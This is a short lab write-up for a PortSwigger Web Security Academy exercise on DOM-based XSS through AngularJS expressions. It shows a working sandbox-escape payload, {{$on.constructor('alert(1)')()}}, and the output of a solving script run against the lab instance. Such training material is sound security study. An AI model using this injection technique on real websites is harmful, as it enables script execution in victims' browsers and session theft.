# Lab: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability in a AngularJS expression within the search functionality.

AngularJS is a popular JavaScript library, which scans the contents of HTML nodes containing the `ng-app` attribute (also known as an AngularJS directive). When a directive is added to the HTML code, you can execute JavaScript expressions within double curly braces. This technique is useful when angle brackets are being encoded.

To solve this lab, perform a cross-site scripting attack that executes an AngularJS expression and calls the `alert` function. 

### Solution

Looking in the devtools we see the site is using Angular expressions and we discover the `ng-app` attribute.

Looking into this we can search something like `{{2+2}}` which will return `4`.

We can exploit XSS with a payload like:

```js
{{$on.constructor('alert(1)')()}}
```

Which triggers an alert and marks the lab as solved.

### Python Solution

See `xss_11.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_11_dom_xss_in_angularjs_expression_with_angle_brackets_and_double_quotes_html-encoded]
└─$ python xss_11.py https://0a2400fe03db58d281bcca1f00df00ae.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: {{$on.constructor('alert(1)')()}}
[+] Lab solved!
```